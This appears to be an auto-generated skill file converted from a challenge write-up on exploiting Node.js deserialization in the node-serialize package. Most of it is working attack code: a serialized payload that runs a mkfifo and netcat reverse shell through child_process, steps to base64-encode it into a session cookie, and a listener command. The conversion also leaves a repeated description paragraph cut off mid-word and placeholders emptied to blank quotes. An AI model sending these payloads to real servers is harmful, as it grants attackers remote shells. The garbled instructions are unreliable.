---
id: challenge-nodejs-deserialization-attack-855a5a
name: nodejs deserialization attack
description: We can use the online tools like RunKit to execute the node package. If you want to do in your local environment, you need to install a npm package first. Next, create the payload for serialization to execute a reverse shell. For instance, the file is named “serialize.js”. In the above code, change "\" and "\" to match your environment. Execute node to generate the payload. Our payload generated in terminal. Next, we need to add IIFE brackets "()" after the function in the generated payload. By doing this, the function will invoke when the object created. For details, please see the awesome po
category: pwn
triggers: [nodejs deserialization attack, general, unknown, nodejs, deserialization, attack]
tools: [netcat, file]
artifacts: [.log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-2aff1db9f752
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# nodejs deserialization attack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-2aff1db9f752.json` (`TECH-9149FCFFBF5B4AE6`)
**Source validation:** `imported`

## When to use

- nodejs deserialization attack
- general
- Unknown

## Steps

### 1. 1. Generate a Payload

We can use the online tools like RunKit to execute the node package. If you want to do in your local environment, you need to install a npm package first. Next, create the payload for serialization to execute a reverse shell. For instance, the file is named “serialize.js”. In the above code, change "\" and "\" to match your environment. Execute node to generate the payload. Our payload generated in terminal. Next, we need to add IIFE brackets "()" after the function in the generated payload. By

```bash
mkdir test
cd test
npm install node-serialize
```

**Expected:** {"rce":"_$$ND_FUNC$$_function() {require('child_process').exec('rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc >/tmp/f', (error, stdout, stderr) => { console.log(stdout); }); } ()"}

### 2. 1. Generate a Payload (command 2)

We can use the online tools like RunKit to execute the node package. If you want to do in your local environment, you need to install a npm package first. Next, create the payload for serialization to execute a reverse shell. For instance, the file is named “serialize.js”. In the above code, change "\" and "\" to match your environment. Execute node to generate the payload. Our payload generated in terminal. Next, we need to add IIFE brackets "()" after the function in the generated payload. By

```bash
let y = {
  rce: function() {
    require('child_process').exec('rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc   >/tmp/f', function(error, stdout, stderr) { console.log(stdout); });
  },
};

let serialize = require('node-serialize');
console.log("Serialized: \n" + serialize.serialize(y));
```

**Expected:** {"rce":"_$$ND_FUNC$$_function() {require('child_process').exec('rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc >/tmp/f', (error, stdout, stderr) => { console.log(stdout); }); } ()"}

### 3. 1. Generate a Payload (command 3)

We can use the online tools like RunKit to execute the node package. If you want to do in your local environment, you need to install a npm package first. Next, create the payload for serialization to execute a reverse shell. For instance, the file is named “serialize.js”. In the above code, change "\" and "\" to match your environment. Execute node to generate the payload. Our payload generated in terminal. Next, we need to add IIFE brackets "()" after the function in the generated payload. By

```bash
node serialize.js
```

**Expected:** {"rce":"_$$ND_FUNC$$_function() {require('child_process').exec('rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc >/tmp/f', (error, stdout, stderr) => { console.log(stdout); }); } ()"}

### 4. 2. Encode a Payload by Base64 and Add to Cookie

Copy the above json object and encode it by Base64, then copy the encoded text. Paste it to the Cookie value of HTTP header in target website.

```bash
Cookie: session=eyJyY2U...iAgfSJ9==
```

### 5. 3. Execute Reverse Shell

Start a listener for reverse shell In target website, reload the page. You should get a shell.

```bash
nc -lvnp
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
